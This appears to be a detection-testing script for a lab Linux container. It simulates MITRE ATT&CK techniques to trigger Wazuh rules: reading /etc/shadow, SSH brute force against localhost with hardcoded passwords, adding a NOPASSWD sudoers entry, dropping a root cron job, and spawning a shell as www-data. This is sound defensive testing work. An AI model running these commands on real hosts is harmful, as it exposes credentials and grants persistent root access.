#!/bin/bash
# Benign, repeatable attacker-signal generator for the Linux endpoint.
# NO real malware. Each block maps to a detection in local_rules.xml.
# Run INSIDE the linux-endpoint container:
#   docker compose exec linux-endpoint bash /attack-sim/linux_attacks.sh
set -x

echo "== T1003.008 credential access: read /etc/shadow =="
cat /etc/shadow > /dev/null 2>&1 || sudo cat /etc/shadow > /dev/null 2>&1

echo "== T1110 SSH brute force (then success) =="
for i in $(seq 1 7); do
  sshpass -p 'wrongpass' ssh -o StrictHostKeyChecking=no -o ConnectTimeout=2 \
    compromised@127.0.0.1 'true' 2>/dev/null
done
sshpass -p 'password123' ssh -o StrictHostKeyChecking=no compromised@127.0.0.1 'whoami' 2>/dev/null

echo "== T1548.003 privilege escalation: tamper sudoers.d =="
echo 'compromised ALL=(ALL) NOPASSWD:ALL' | sudo tee /etc/sudoers.d/99-evil >/dev/null

echo "== T1053.003 persistence: drop a cron job =="
echo '* * * * * root /usr/bin/id > /tmp/beacon' | sudo tee /etc/cron.d/larkspur-beacon >/dev/null

echo "== T1059.004 web service spawns shell =="
sudo -u www-data bash -c 'nginx -v; bash -c "id"' 2>/dev/null || bash -c 'id'

echo "Done. Check the Wazuh dashboard for detections 100100-100150."
